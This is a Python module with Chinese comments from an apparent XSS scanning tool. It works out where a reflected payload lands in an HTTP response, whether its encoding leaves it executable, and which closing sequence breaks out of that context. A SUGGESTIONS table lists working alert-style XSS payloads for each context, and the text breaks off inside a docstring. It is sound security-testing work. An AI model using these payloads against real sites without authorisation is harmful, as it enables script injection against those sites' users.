"""XSS 反射上下文分析 (纯函数 / 纯数据, 无网络、无 IO、无第三方依赖)。

为什么这么判
============

1. "响应里出现了 payload" ≠ "浏览器会执行它"。
   服务端把 `<` 实体化成 `&lt;` 后原样输出时, 字面串匹配 (`<script>alert(1)</script>`)
   什么都找不到 —— 浏览器也确实不会执行, 所以旧判定 (`agents/injection.XSS_REFLECT_SIGS`)
   这里的"漏报"其实判对了, 真正的问题是它分不清下面几种局面:
     - 完全没反射                    -> found=False, encoding="absent"
     - 反射了但被实体化 (不可利用)    -> found=True,  encoding="html-entity"
     - 原样反射在 HTML 文本里 (可利用) -> found=True,  encoding="raw", context="html-text"
     - 反射进属性 / JS 串里 (要先闭合) -> found=True,  encoding="raw", context="attr-*"/"js-string-*"
   因此本模块先把正文**归一化**(HTML 实体 / URL 百分号 / JS 转义) 再查找, 并把
   `found`(是否出现) 与 `executable`(浏览器是否可能执行) 拆成两个独立结论。

2. 同一个 payload 换个落点就失效, 所以必须回答"落在哪里"。
   实现以反射点为界**向左扫描**, 维护 HTML / JS / CSS 的结构状态 (标签内 / 引号内 /
   注释内 / <script> 内 / <textarea> 内 ...), 据此给 context。只做子串匹配、或者只看
   反射点右边, 会把 "<script> 之外的普通文本" 误判成 js-inline, 于是给出根本用不上的
   `<script>` 变体。

3. `executable` = 编码允许 (raw) 且落点已被**这段** payload 打破 (breakout)。
   - html-entity / url-encoded / js-escaped / 部分截断 => 惰性文本, 一律 False;
   - raw 但落在 js 字符串里、payload 又没带引号 => False, 同时给出 break_out_of,
     并在 evidence 里写明"需闭合后可能可利用" (需求要求这种保守判定);
   - raw 落在事件处理属性 (onerror=) / `javascript:` URL 属性 / srcdoc => 直接 True;
   - raw 落在 HTML 文本里但 payload 不含可执行标签 (例如只反射了一个 `1`) => False;
   - raw 落在 <script> 里但 payload 不像可执行 JS (没有函数调用、也没带 </script>) => False;
   - 纯 JSON 文档里的反射自身不会执行, 要消费端渲染 / HTML 内嵌 JSON 才有戏 => False。
   即 "落在能执行的位置" 之外, 还要 "这段 payload 自己带得动执行", 否则只是把不可利用说成可利用。

4. `payload_plan()` 只对 `encoding == "raw"` 的反射给下一步候选, 惰性反射返回 `[]`
   —— 不给"再试一次就能打通"的假希望, 语义见该函数 docstring。

已知边界 (故意保守, 别当 bug)
=============================
- 百分号解码是全正文级的: 反射点若恰好落在一个自身就带 %XX 的 URL 里, 解码后可能凑出
  完整 payload 而被判成 url-encoded。此时 `index`/`reflection` 会指向真实位置, 人肉核对
  一眼就能排掉; 由于 url-encoded 一律 executable=False, 误判不会给出"可打"的结论。
- 未做 `<noscript>` / `<xmp>` / 正则字面量等冷门原始文本元素的建模, 这些位置会退化成
  html-text; `_js_state` 也不识别正则字面量里的引号。
- 落点判定只看左边: payload 自己带的结构 (例如 payload 内含 `</script>`) 不参与 context,
  而是通过 executable/breakout 结论体现。
"""

from __future__ import annotations

import bisect
import html
import re
from dataclasses import dataclass
from urllib.parse import unquote

__all__ = ["Reflection", "analyze", "payload_plan", "CONTEXTS", "ENCODINGS", "SUGGESTIONS"]

CONTEXTS = ("html-text", "tag-attribute", "attr-quoted-double", "attr-quoted-single", "attr-unquoted",
            "js-string-double", "js-string-single", "js-inline", "json-value", "comment",
            "textarea", "title", "css", "none")
ENCODINGS = ("raw", "html-entity", "url-encoded", "js-escaped", "mixed", "absent")

# 只看左半边的结构状态, 内部用的落点细节 (不对外暴露)
_RAW_TEXT_TAGS = ("script", "style", "textarea", "title")
_CTX_QUOTE = {"attr-quoted-double": '"', "attr-quoted-single": "'",
              "js-string-single": "'", "js-string-double": '"'}
_URL_ATTRS = {"href", "src", "action", "formaction", "xlink:href", "data", "poster",
              "background", "dynsrc", "lowsrc"}
_CONTEXT_RANK = {"html-text": 6, "js-inline": 6, "attr-quoted-double": 5, "attr-quoted-single": 5,
                 "attr-unquoted": 4, "tag-attribute": 4, "js-string-single": 3, "js-string-double": 3,
                 "json-value": 2, "textarea": 2, "title": 2, "css": 2, "comment": 1, "none": 0}

# 只反射了 payload 的一小段属于噪音: 必须"连续命中得足够长 + 占比足够高"才算部分反射
_PARTIAL_MIN_RATIO = 0.75
_PARTIAL_MIN_CHARS = 6
_MAX_OCCURRENCES = 20
_MAX_ANCHORS = 30
_SNIPPET_PAD = 24
_SNIPPET_MAX = 160


@dataclass(frozen=True)
class Reflection:
    """一次反射的完整结论。frozen: 结论不可变, 便于进台账 / 比较。"""

    found: bool                 # payload 是否在响应中出现 (任何形式)
    context: str | None          # 见 CONTEXTS; found=False 时为 None
    encoding: str                # 见 ENCODINGS
    executable: bool             # 按该上下文判断: 这段反射浏览器是否可能执行
    break_out_of: str | None     # 该上下文需要的闭合前缀 (与当前 payload 是否已闭合无关)
    suggestions: list[str]       # 针对该上下文的候选 payload 片段 (含闭合形式)
    evidence: str                # 便于写进台账的一句话依据
    # ---- 以下为约定签名之外的附加字段 (可不用, 供接线 / 台账 / 前端展示) ----
    index: int | None = None          # 反射点在原始正文中的偏移 (映射自解码文本)
    encoded_index: int | None = None  # 反射点在归一化(解码后)文本里的偏移
    attribute: str | None = None      # 落点所在属性名 (小写, 如 onerror / href)
    attribute_executable: bool = False  # 该属性本身是否"可执行属性" (on* / javascript: URL / srcdoc)
    reflection: str = ""              # 正文里实际观测到的片段 (已截断, 便于人工核对)
    decoded_only: bool = False        # 原始正文里没有完整命中, 只在解码/部分命中里出现
    coverage: float = 0.0             # payload 的连续命中比例 (1.0 = 完整反射)
    tag: str | None = None            # 落点所在标签名 (小写)
    marker_used: bool = False         # 是否借 marker 通配定位 (marker 区被服务端改写)
    notes: tuple[str, ...] = ()       # 其它判定细节 (落点左半边看到的状态等)


# --------------------------------------------------------------------------------------
# 编码归一化: 先把 HTML 实体 / URL 百分号 / JS 转义还原, 再查找 payload
# --------------------------------------------------------------------------------------

_ATOM_RE = re.compile(
    r"&(?:#[0-9]{1,7}|#[xX][0-9a-fA-F]{1,6}|[A-Za-z][A-Za-z0-9]{1,31});"   # HTML 实体
    r"|%[0-9a-fA-F]{2}"                                                    # URL 百分号
    r"|\\u\{[0-9a-fA-F]{1,6}\}|\\u[0-9a-fA-F]{4}|\\x[0-9a-fA-F]{2}"         # JS 十六进制/Unicode
    r"|\\(?:['\"\\/nrtbf])"                                                # JS 字符转义
)
_JS_SIMPLE = {"n": "\n", "r": "\r", "t": "\t", "b": "\b", "f": "\f",
              "'": "'", '"': '"', "\\": "\\", "/": "/"}


@dataclass(frozen=True)
class _Atom:
    """正文里一处"被转义文本"在归一化文本中的位置与形态。"""

    canon_start: int
    canon_end: int
    raw_start: int
    raw_end: int
    form: str  # html-entity | url-encoded | js-escaped


@dataclass(frozen=True)
class _Decoded:
    """归一化结果: 解码文本 + 转义原子表 (用来把解码下标映射回原始下标 / 判断形态)。"""

    text: str
    atoms: tuple[_Atom, ...]
    ends: tuple[int, ...]

    def forms(self, start: int, end: int) -> set[str]:
        """[start, end) 这段解码文本里出现了哪些转义形态 (原样字符不计入)。"""
        out: set[str] = set()
        k = bisect.bisect_right(self.ends, start)
        while k < len(self.atoms) and self.atoms[k].canon_start < end:
            out.add(self.atoms[k].form)
            k += 1
        return out

    def raw_anchor(self, canon_idx: int) -> tuple[int, str]:
        """解码下标 -> (原始正文下标, 该处形态)。落在原子内则指向原子的起点。"""
        k = bisect.bisect_right(self.ends, canon_idx)
        if k < len(self.atoms) and self.atoms[k].canon_start <= canon_idx:
            return self.atoms[k].raw_start, self.atoms[k].form
        shift = 0
        for atom in self.atoms[:k]:
            shift += (atom.raw_end - atom.raw_start) - (atom.canon_end - atom.canon_start)
        return canon_idx + shift, "raw"


def _decode_atom(text: str) -> tuple[str, str] | None:
    """把一个转义片段还原成明文; 认不出来就返回 None (当作原样字符)。"""
    if text.startswith("&"):
        value = html.unescape(text)
        return (value, "html-entity") if value != text else None
    if text.startswith("%"):
        value = unquote(text)
        return (value, "url-encoded") if value != text else None
    if text.startswith("\\u{"):
        try:
            return chr(int(text[3:-1], 16)), "js-escaped"
        except ValueError:
            return None
    if text.startswith("\\u") or text.startswith("\\x"):
        try:
            return chr(int(text[2:], 16)), "js-escaped"
        except ValueError:
            return None
    char = text[1:]
    return (_JS_SIMPLE[char], "js-escaped") if char in _JS_SIMPLE else None


def _canonicalize(body: str) -> _Decoded:
    """把正文归一化成"解码后文本 + 原子表"。

    这样 `&lt;` / `%3C` / `\\u003c` 都能还原成 `<` 参与匹配 —— 而"能不能执行"由形态决定,
    与"能不能匹配上"解耦 (实体化匹配得上, 但 executable=False)。
    """
    parts: list[str] = []
    atoms: list[_Atom] = []
    canon_len = 0
    last = 0
    for match in _ATOM_RE.finditer(body):
        parts.append(body[last:match.start()])
        canon_len += match.start() - last
        decoded = _decode_atom(match.group(0))
        if decoded is None:
            parts.append(match.group(0))
            canon_len += match.end() - match.start()
        else:
            value, form = decoded
            atoms.append(_Atom(canon_len, canon_len + len(value), match.start(), match.end(), form))
            parts.append(value)
            canon_len += len(value)
        last = match.end()
    parts.append(body[last:])
    return _Decoded("".join(parts), tuple(atoms), tuple(a.canon_end for a in atoms))


def _encoding_of(forms: set[str], *, complete: bool) -> str:
    """编码结论只由"被转义的原子形态"决定: 原样字符 (img / = / x) 不构成 mixed。

    不完整匹配 (截断 / 只有一段) 一律记 mixed —— 因为它既不是原样反射, 也不是整段被同一种
    方式编码。
    """
    if not complete:
        return "mixed"
    if not forms:
        return "raw"
    if len(forms) == 1:
        return next(iter(forms))
    return "mixed"


_ENCODING_DESC = {
    "raw": "原文直接出现 (< > 引号都没被处理)",
    "html-entity": "特殊字符被 HTML 实体化 (&lt; &gt; &quot; 等) -> 浏览器不按标签解析",
    "url-encoded": "被 URL 百分号编码 (%3C 等) -> 浏览器不还原",
    "js-escaped": "被 JS 转义 (\\x3c \\u003c \\' 等) -> 落在字符串里出不来",
    "mixed": "只有部分片段连续命中 / 多种编码混用 -> 不是完整反射",
    "absent": "正文里完全没有该 payload (含各编码形式)",
}


# --------------------------------------------------------------------------------------
# 落点判定: 以反射点为界向左扫描 HTML / JS / CSS 结构状态
# --------------------------------------------------------------------------------------

@dataclass(frozen=True)
class _Placement:
    """反射点左侧状态推出的落点。"""

    context: str
    tag: str | None = None
    attribute: str | None = None
    attribute_executable: bool = False
    break_out_of: str | None = None
    quote: str | None = None
    js_state: str | None = None   # code | string | template | line-comment | block-comment
    embedded_json: bool = False   # 落在 HTML 内嵌 <script> 的 JSON 数据里
    standalone_json: bool = False  # 整个响应就是一个 JSON 文档
    notes: tuple[str, ...] = ()


_TAG_OPEN_RE = re.compile(r"<(/?)([A-Za-z][-A-Za-z0-9:_.]*)")
_EVENT_ATTR_RE = re.compile(r"\bon[a-z]{3,}\s*=", re.I)
_JS_URL_RE = re.compile(r"j[\s\x00-\x20]*a[\s\x00-\x20]*v[\s\x00-\x20]*a[\s\x00-\x20]*s[\s\x00-\x20]*"
                        r"c[\s\x00-\x20]*r[\s\x00-\x20]*i[\s\x00-\x20]*p[\s\x00-\x20]*t\s*:", re.I)
_ACTIVE_TAG_RE = re.compile(r"<(?:script|svg|img|image|iframe|object|embed|math|details|input|video|audio|marquee|body|frameset)\b", re.I)
_JS_CODE_RE = re.compile(r"[A-Za-z_$][\w$.]*\s*\(")
_JSON_SCRIPT_TYPE_RE = re.compile(r"\btype\s*=\s*[\"']?[^\"'\s>]*(?:json|importmap|speculationrules)", re.I)


def _tag_end(body: str, start: int) -> int:
    """返回 `>` 的下标 (跳过引号内的 >); 未闭合到文末返回 -1。"""
    quote = None
    i = start + 1
    while i < len(body):
        char = body[i]
        if quote is not None:
            if char == quote:
                quote = None
        elif char in "\"'":
            quote = char
        elif char == ">":
            return i
        i += 1
    return -1


def _find_close_tag(low_body: str, name: str, start: int) -> int:
    """在已小写的正文里找 `</name` 的位置 (后面必须跟空白 / > / / 才算); 找不到返回 -1。"""
    needle = "</" + name
    at = start
    while True:
        at = low_body.find(needle, at)
        if at < 0:
            return -1
        after = at + len(needle)
        if after >= len(low_body) or low_body[after] in "> \t\r\n/":
            return at
        at = after


def _parse_tag_prefix(prefix: str) -> tuple[str | None, str | None, str]:
    """解析从 `<` 到反射点的标签前缀, 返回 (属性名, 引号, 位置状态)。

    位置状态: name / before_value / value / outside (属性之间) —— 反射点就是按这个状态定
    attr-quoted-* / attr-unquoted / tag-attribute。
    """
    match = _TAG_OPEN_RE.match(prefix)
    i = match.end() if match else min(1, len(prefix))
    size = len(prefix)
    attribute: str | None = None
    name_start = -1
    quote: str | None = None
    state = "outside"
    while i < size:
        char = prefix[i]
        if state == "outside":
            if char.isspace() or char == "/":
                i += 1
            elif char == "=":            # 裸 "=" (属性名缺失)
                attribute = None
                state = "before_value"
                i += 1
            else:
                name_start = i
                state = "name"
                i += 1
        elif state == "name":
            if char.isspace() or char == "=" or char == "/":
                attribute = prefix[name_start:i].lower()
                state = "before_value" if char == "=" else "outside"
                i += 1
            else:
                i += 1
        elif state == "before_value":
            if char.isspace():
                i += 1
            elif char in "\"'":
                quote = char
                state = "value"
                i += 1
            else:
                quote = None
                state = "value"          # 不前进: 下一轮按 value 分支吃掉这个字符
        else:  # value
            if quote is not None:
                if char == quote:
                    quote = None
                    state = "outside"
                i += 1
            else:
                if char.isspace() or char == ">":
                    state = "outside"
                i += 1
    if state == "name":
        attribute = prefix[name_start:].lower()   # 反射点正好落在属性名里
    return attribute, quote, state


def _classify_tag(body: str, tag_start: int, pos: int, name: str, payload: str) -> _Placement:
    """反射点在标签内部: 再区分"引号值里 / 无引号值里 / 属性名或属性之间"。"""
    attribute, quote, state = _parse_tag_prefix(body[tag_start:pos])
    low_attr = (attribute or "").lower()
    attr_exec = False
    if low_attr.startswith("on") and len(low_attr) > 2:
        attr_exec = True                                   # onerror= / onload= ... 值就是 JS
    elif low_attr == "srcdoc":
        attr_exec = True                                   # srcdoc 的值是 HTML 文本
    elif low_attr in _URL_ATTRS and _JS_URL_RE.search(payload):
        attr_exec = True                                   # href/src="javascript:..." 会执行
    if state == "value":
        if quote == '"':
            return _Placement("attr-quoted-double", tag=name, attribute=attribute, quote='"',
                              attribute_executable=attr_exec, break_out_of='"',
                              notes=("落在双引号属性值里",))
        if quote == "'":
            return _Placement("attr-quoted-single", tag=name, attribute=attribute, quote="'",
                              attribute_executable=attr_exec, break_out_of="'",
                              notes=("落在单引号属性值里",))
        return _Placement("attr-unquoted", tag=name, attribute=attribute, attribute_executable=attr_exec,
                          break_out_of=" ", notes=("落在无引号属性值里",))
    if state == "before_value":
        return _Placement("attr-unquoted", tag=name, attribute=attribute, attribute_executable=attr_exec,
                          break_out_of=" ", notes=("反射点紧跟在 = 之后, 属性值还没开始",))
    return _Placement("tag-attribute", tag=name, attribute=attribute, attribute_executable=attr_exec,
                      break_out_of=">",
                      notes=("落在标签内部 (属性名 / 属性之间), 不能直接开新标签",))


def _js_state(content: str) -> tuple[str, str | None]:
    """扫描反射点之前的 JS 片段, 返回 (状态, 引号)。不识别正则字面量 (已知边界)。"""
    state = "code"
    quote: str | None = None
    i = 0
    size = len(content)
    while i < size:
        char = content[i]
        if state == "line-comment":
            if char in "\n\r":
                state = "code"
        elif state == "block-comment":
            if char == "*" and i + 1 < size and content[i + 1] == "/":
                state = "code"
                i += 2
                continue
        elif state in ("string", "template"):
            if char == "\\":
                i += 2
                continue
            if char == quote:
                state = "code"
                quote = None
        else:  # code
            if char == "/" and i + 1 < size and content[i + 1] == "/":
                state = "line-comment"
                i += 2
                continue
            if char == "/" and i + 1 < size and content[i + 1] == "*":
                state = "block-comment"
                i += 2
                continue
            if char in "\"'":
                state = "string"
                quote = char
            elif char == "`":
                state = "template"
                quote = "`"
        i += 1
    return state, quote


def _json_script(attrs: str, content: str) -> bool:
    """HTML 内嵌 JSON 数据块的识别: type=application/json / importmap / 内容以 { [ 开头。"""
    if _JSON_SCRIPT_TYPE_RE.search(attrs):
        return True
    return content.lstrip()[:1] in ("{", "[")


def _classify_raw_text(name: str, content: str, attrs: str) -> _Placement:
    """反射点落在 <script>/<style>/<textarea>/<title> 的原始文本里。"""
    if name == "script":
        if _json_script(attrs, content):
            return _Placement("json-value", tag="script", break_out_of="</script>", embedded_json=True,
                              notes=("落在 HTML 内嵌 <script> 的 JSON 数据里",))
        state, quote = _js_state(content)
        if state == "string":
            single = quote == "'"
            return _Placement("js-string-single" if single else "js-string-double", tag="script",
                              quote=quote, break_out_of=quote,
                              notes=(f"落在 <script> 内的{'单' if single else '双'}引号字符串里",))
        if state == "template":
            return _Placement("js-inline", tag="script", quote="`", break_out_of="`",
                              notes=("落在 <script> 的模板串里 (需 ${...} 插值或闭合反引号)",))
        if state == "line-comment":
            return _Placement("js-inline", tag="script", break_out_of="\n",
                              notes=("落在 <script> 的 // 注释里 (需换行跳出)",))
        if state == "block-comment":
            return _Placement("js-inline", tag="script", break_out_of="*/",
                              notes=("落在 <script> 的 /* */ 注释里",))
        return _Placement("js-inline", tag="script", notes=("落在 <script> 的 JS 代码位置",))
    if name == "style":
        return _Placement("css", tag="style", break_out_of="</style>", notes=("落在 <style> 的 CSS 里",))
    return _Placement(name, tag=name, break_out_of=f"</{name}>", notes=(f"落在 <{name}> 的原始文本里",))


def _place_html(body: str, pos: int, payload: str) -> _Placement:
    """HTML 文档的落点扫描: 只处理 pos 左侧的内容。"""
    low: str | None = None
    i = 0
    size = len(body)
    while i < pos:
        if body.startswith("<!--", i):
            end = body.find("-->", i + 4)
            bang = body.find("--!>", i + 4)
            if bang != -1 and (end == -1 or bang < end):
                end, span = bang, 4
            else:
                span = 3
            if end == -1 or end + span > pos:
                return _Placement("comment", break_out_of="-->", notes=("落在 HTML 注释里",))
            i = end + span
            continue
        if body[i] != "<":
            i += 1
            continue
        match = _TAG_OPEN_RE.match(body, i)
        if match is None:                       # 字面 `<`, 不是标签
            i += 1
            continue
        name = match.group(2).lower()
        end = _tag_end(body, i)
        if end == -1 or end >= pos:             # 标签没闭合到反射点 => 反射点在标签内部
            return _classify_tag(body, i, pos, name, payload)
        if match.group(1) == "" and name in _RAW_TEXT_TAGS and not body[match.end():end].rstrip().endswith("/"):
            if low is None:
                low = body.lower()
            close = _find_close_tag(low, name, end + 1)
            if close == -1 or close >= pos:     # 反射点还在原始文本元素里
                return _classify_raw_text(name, body[end + 1:pos], body[match.end():end])
            close_end = _tag_end(body, close)
            i = close_end + 1 if close_end >= 0 else size
            continue
        i = end + 1
    return _Placement("html-text")


def _place_json(body: str, pos: int) -> _Placement:
    """整个响应就是一个 JSON 文档: 判断反射点是否在字符串里 (键还是值)。"""
    in_string = False
    quote: str | None = None
    escaped = False
    last_significant = ""
    i = 0
    while i < pos:
        char = body[i]
        if in_string:
            if escaped:
                escaped = False
            elif char == "\\":
                escaped = True
            elif char == quote:
                in_string = False
        elif char in "\"'":
            in_string = True
            quote = char
        elif not char.isspace():
            last_significant = char
        i += 1
    if in_string:
        is_value = last_significant == ":"
        return _Placement("json-value", quote=quote, break_out_of=quote, standalone_json=True,
                          notes=(f"落在 JSON 字符串内 ({'值' if is_value else '键'})",))
    return _Placement("json-value", standalone_json=True,
                      notes=("落在 JSON 结构里 (非字符串), 反射是原始 JSON 文本",))


def _place(body: str, pos: int, payload: str) -> _Placement:
    """落点判定总入口: 纯 JSON 文档走 JSON 判定, 其余走 HTML 状态扫描。"""
    if body.lstrip()[:1] in ("{", "["):
        return _place_json(body, pos)
    return _place_html(body, pos, payload)


# --------------------------------------------------------------------------------------
# 可利用性判定: 编码允许 (raw) + 这段 payload 打破了落点结构
# --------------------------------------------------------------------------------------

def _active_markup(payload: str) -> bool:
    """payload 里是否带"能执行"的标签构造 (启发式)。"""
    low = payload.lower()
    if any(token in low for token in ("<script", "<svg", "<iframe", "<object", "<embed", "<math", "<details")):
        return True
    return bool(_ACTIVE_TAG_RE.search(payload)) and bool(_EVENT_ATTR_RE.search(payload) or "javascript:" in low)


def _breakout(placement: _Placement, payload: str) -> tuple[bool, str]:
    """这段 payload 是否已经打破落点结构; 第二个返回值是判定理由 (写进 evidence)。"""
    context = placement.context
    low = payload.lower()
    if context == "html-text":
        if _active_markup(payload):
            return True, "payload 自带可执行标签"
        return False, "落点是 HTML 文本, 但 payload 不含可执行标签 (需换 <img src=x onerror=...> 这类 payload)"
    if context == "tag-attribute":
        if ">" in payload:
            return True, "payload 含 '>' 可先关闭当前标签再开新标签"
        if _EVENT_ATTR_RE.search(payload):
            return True, "payload 直接补了一个 on* 事件属性"
        return False, "需闭合后可能可利用: 落在标签内部, 需 '>' 先关闭当前标签"
    if context in _CTX_QUOTE:
        quote = _CTX_QUOTE[context]
        if placement.attribute_executable:
            return True, f"{placement.attribute} 属性本身可执行 ({'事件处理' if (placement.attribute or '').startswith('on') else 'JS URL / HTML 值'})"
        if quote in payload:
            return True, f"payload 含 {quote} 可闭合当前{'字符串' if context.startswith('js') else '属性值'}"
        if context.startswith("js") and "</script" in low:
            return True, "payload 含 </script> 可跳出 script 块"
        return False, f"需闭合后可能可利用: 当前 payload 未包含 {quote}"
    if context == "attr-unquoted":
        if placement.attribute_executable:
            return True, f"{placement.attribute} 属性本身可执行"
        if " " in payload or "\t" in payload or ">" in payload:
            return True, "payload 含空白 / '>' 可终止无引号属性值"
        return False, "需闭合后可能可利用: 无引号属性值, 需空格或 '>' 才能终止当前值"
    if context == "js-inline":
        if placement.js_state == "template":
            if not ("${" in payload or "`" in payload):
                return False, "需闭合后可能可利用: 落在模板串里, 需 ${...} 插值或闭合反引号"
        elif placement.js_state == "line-comment":
            if not ("\n" in payload or "\r" in payload or "-->" in payload):
                return False, "需闭合后可能可利用: 落在 // 注释里, 需换行跳出"
        elif placement.js_state == "block-comment":
            if "*/" not in payload:
                return False, "需闭合后可能可利用: 落在 /* */ 注释里, 需 */ 结束"
        if _JS_CODE_RE.search(payload) or "</script" in low:
            return True, "落点是 <script> 内的 JS 代码位置, payload 带可执行 JS 调用 / </script>"
        return False, "落点是 <script> 内的 JS, 但 payload 不像可执行 JS (需 alert(1) 这类调用)"
    if context == "comment":
        if "-->" in payload or "--!>" in payload:
            return True, "payload 含 --> 可结束注释"
        return False, "需闭合后可能可利用: 落在注释里, 需 '-->' 结束注释"
    if context in ("textarea", "title"):
        if f"</{context}" in low:
            return True, f"payload 含 </{context}> 可结束原始文本元素"
        return False, f"需闭合后可能可利用: 落在 <{context}> 原始文本里, 需 '</{context}>'"
    if context == "css":
        if "</style" in low:
            return True, "payload 含 </style> 可结束样式块"
        return False, "需闭合后可能可利用: 落在 <style> 里, 需 '</style>' 结束样式块"
    if context == "json-value":
        if placement.embedded_json and "</script" in low:
            return True, "payload 含 </script> 可结束内嵌 JSON 的 script 块"
        return False, "纯 JSON 文档里的反射自身不会执行 (需消费端渲染 / HTML 内嵌 JSON)"
    return False, "落点结构无法判定, 按不可执行处理"


# --------------------------------------------------------------------------------------
# 候选 payload 片段 (按上下文给, 都是"含闭合的完整片段")
# --------------------------------------------------------------------------------------

SUGGESTIONS: dict[str, tuple[str, ...]] = {
    "html-text": ("<img src=x onerror=alert(1)>", "<svg onload=alert(1)>", "<script>alert(1)</script>"),
    "tag-attribute": (" onmouseover=alert(1) x=", " autofocus onfocus=alert(1) x=", "><img src=x onerror=alert(1)>"),
    "attr-quoted-double": ('" onmouseover=alert(1) x="', '"><img src=x onerror=alert(1)>', '" autofocus onfocus=alert(1) x="'),
    "attr-quoted-single": ("' onmouseover=alert(1) x='", "'><img src=x onerror=alert(1)>", "' autofocus onfocus=alert(1) x='"),
    "attr-unquoted": (" onmouseover=alert(1) x=", " autofocus onfocus=alert(1) x=", "><img src=x onerror=alert(1)>"),
    "js-string-single": ("';alert(1);//", "\\';alert(1);//", "</script><img src=x onerror=alert(1)>"),
    "js-string-double": ('";alert(1);//', '\\";alert(1);//', "</script><img src=x onerror=alert(1)>"),
    "js-inline": ("alert(1)", "alert(document.domain)", "</script><img src=x onerror=alert(1)>"),
    "json-value": ("</script><img src=x onerror=alert(1)>", '";alert(1);//'),
    "comment": ("--><img src=x onerror=alert(1)>", "--!><img src=x onerror=alert(1)>"),
    "textarea": ("</textarea><img src=x onerror=alert(1)>", "</textarea><svg onload=alert(1)>"),
    "title": ("</title><img src=x onerror=alert(1)>", "</title><svg onload=alert(1)>"),
    "css": ("</style><img src=x onerror=alert(1)>", "</style><script>alert(1)</script>"),
    "none": (),
}


def _suggestions(placement: _Placement) -> list[str]:
    base = list(SUGGESTIONS.get(placement.context, ()))
    if placement.attribute_executable:
        base = ["alert(1)", "alert(document.domain)"] + base   # 属性值本身就是 JS/HTML, 直接给 JS
    return base


# --------------------------------------------------------------------------------------
# 查找 / 片段 / 台账文字
# --------------------------------------------------------------------------------------

def _occurrences(text: str, payload: str, *, limit: int = _MAX_OCCURRENCES) -> list[int]:
    hits: list[int] = []
    start = 0
    while len(hits) < limit:
        idx = text.find(payload, start)
        if idx < 0:
            break
        hits.append(idx)
        start = idx + 1
    return hits


def _snippet(body: str, index: int, span: int) -> str:
    left = max(0, index - _SNIPPET_PAD)
    right = min(len(body), index + max(span, 1) + _SNIPPET_PAD)
    text = body[left:right].replace("\r", " ").replace("\n", "\\n").replace("\t", " ")
    if len(text) > _SNIPPET_MAX:
        text = text[:_SNIPPET_MAX] + "..."
    return text


def _placement_desc(placement: _Placement) -> str:
    bits: list[str] = []
    if placement.tag:
        bits.append(f"标签 <{placement.tag}>")
    if placement.attribute:
        bits.append(f"属性 {placement.attribute}")
    if placement.quote:
        bits.append(f"引号 {placement.quote}")
    if placement.js_state and placement.js_state != "code":
        bits.append(f"JS 状态 {placement.js_state}")
    if placement.attribute_executable:
        bits.append("可执行属性 (on* / javascript: / srcdoc)")
    if placement.embedded_json:
        bits.append("HTML 内嵌 JSON")
    if placement.standalone_json:
        bits.append("独立 JSON 文档")
    return ", ".join(bits) if bits else "无特殊结构"


def _evidence(*, found: bool, hits: int, index: int | None, placement: _Placement | None,
              encoding: str, executable: bool, reason: str, extra: str = "") -> str:
    if not found:
        return f"命中 0 处: {_ENCODING_DESC['absent']} -> 未反射 (不可利用)"
    parts = [f"命中 {hits} 处 (取 offset {index})"]
    if placement is not None:
        parts.append(f"落点 {placement.context} ({_placement_desc(placement)})")
    parts.append(f"编码 {encoding} ({_ENCODING_DESC.get(encoding, '?')})")
    parts.append(f"判定 {'可能执行' if executable else '不可执行'}: {reason}")
    if extra:
        parts.append(extra)
    return "; ".join(parts)


def _make(*, found: bool, context: str | None, encoding: str, executable: bool,
          break_out_of: str | None, suggestions: list[str], evidence: str,
          index: int | None = None, encoded_index: int | None = None, attribute: str | None = None,
          attribute_executable: bool = False, reflection: str = "", decoded_only: bool = False,
          coverage: float = 0.0, tag: str | None = None, marker_used: bool = False,
          notes: tuple[str, ...] = ()) -> Reflection:
    return Reflection(found=found, context=context, encoding=encoding, executable=executable,
                      break_out_of=break_out_of, suggestions=list(suggestions), evidence=evidence,
                      index=index, encoded_index=encoded_index, attribute=attribute,
                      attribute_executable=attribute_executable, reflection=reflection,
                      decoded_only=decoded_only, coverage=round(coverage, 4), tag=tag,
                      marker_used=marker_used, notes=tuple(notes))


def _absent(reason: str = "") -> Reflection:
    text = f"命中 0 处: {_ENCODING_DESC['absent']} -> 未反射 (不可利用)"
    if reason:
        text += f" ({reason})"
    return _make(found=False, context=None, encoding="absent", executable=False, break_out_of=None,
                 suggestions=[], evidence=text, notes=("未反射: 不参与深度判定",))


def _best_raw(body: str, payload: str, hits: list[int]) -> tuple[int, _Placement, bool, str]:
    """多处原文反射时取"最值得报"的一处: 先看能否执行, 再看落点是否更直接。"""
    best: tuple[tuple[int, int, int], int, _Placement, bool, str] | None = None
    for index in hits:
        placement = _place(body, index, payload)
        escaped, reason = _breakout(placement, payload)
        key = (1 if escaped else 0, _CONTEXT_RANK.get(placement.context, 0), -index)
        if best is None or key > best[0]:
            best = (key, index, placement, escaped, reason)
    assert best is not None
    return best[1], best[2], best[3], best[4]


def _anchor_tokens(payload: str) -> list[str]:
    tokens: list[str] = []
    for match in re.finditer(r"[A-Za-z0-9_]{3,}|[<>=/'\"()\[\];{}]", payload):
        token = match.group(0)
        if token not in tokens:
            tokens.append(token)
    tokens.sort(key=len, reverse=True)
    return tokens[:6]


def _coverage(text: str, payload: str) -> tuple[int, int, int]:
    """在归一化文本里找 payload 的最长**连续**命中片段 (锚点对齐)。

    返回 (命中字符数, 片段在 payload 里的起点, 片段在文本里的起点)。散落的同名 token 不会
    被算进来 —— 这样"只反射了 payload 里的一个 1"不会被误判成反射 (需求要求的噪音负例)。
    """
    best_size = 0
    best_payload_at = 0
    best_text_at = 0
    for token in _anchor_tokens(payload):
        payload_positions = [i for i in range(len(payload)) if payload.startswith(token, i)][:4]
        start = 0
        anchors = 0
        while anchors < _MAX_ANCHORS:
            at = text.find(token, start)
            if at < 0:
                break
            for payload_at in payload_positions:
                left = 0
                while (at - left - 1 >= 0 and payload_at - left - 1 >= 0
                       and text[at - left - 1] == payload[payload_at - left - 1]):
                    left += 1
                right = 0
                while (at + len(token) + right < len(text) and payload_at + len(token) + right < len(payload)
                       and text[at + len(token) + right] == payload[payload_at + len(token) + right]):
                    right += 1
                size = left + len(token) + right
                if size > best_size:
                    best_size = size
                    best_payload_at = payload_at - left
                    best_text_at = at - left
            start = at + 1
            anchors += 1
    return best_size, best_payload_at, best_text_at


# --------------------------------------------------------------------------------------
# 对外接口
# --------------------------------------------------------------------------------------

def analyze(body: str, payload: str, *, marker: str = "") -> Reflection:
    """判断 payload 反射到了什么上下文、浏览器会不会执行、该用什么 payload 打破上下文。

    纯函数: 不联网、不落盘、不改入参, 同一 (body, payload, marker) 必得同一结论。
    判定顺序 (先到先得, 保证"原样反射"永远优先于"解码后反射"):
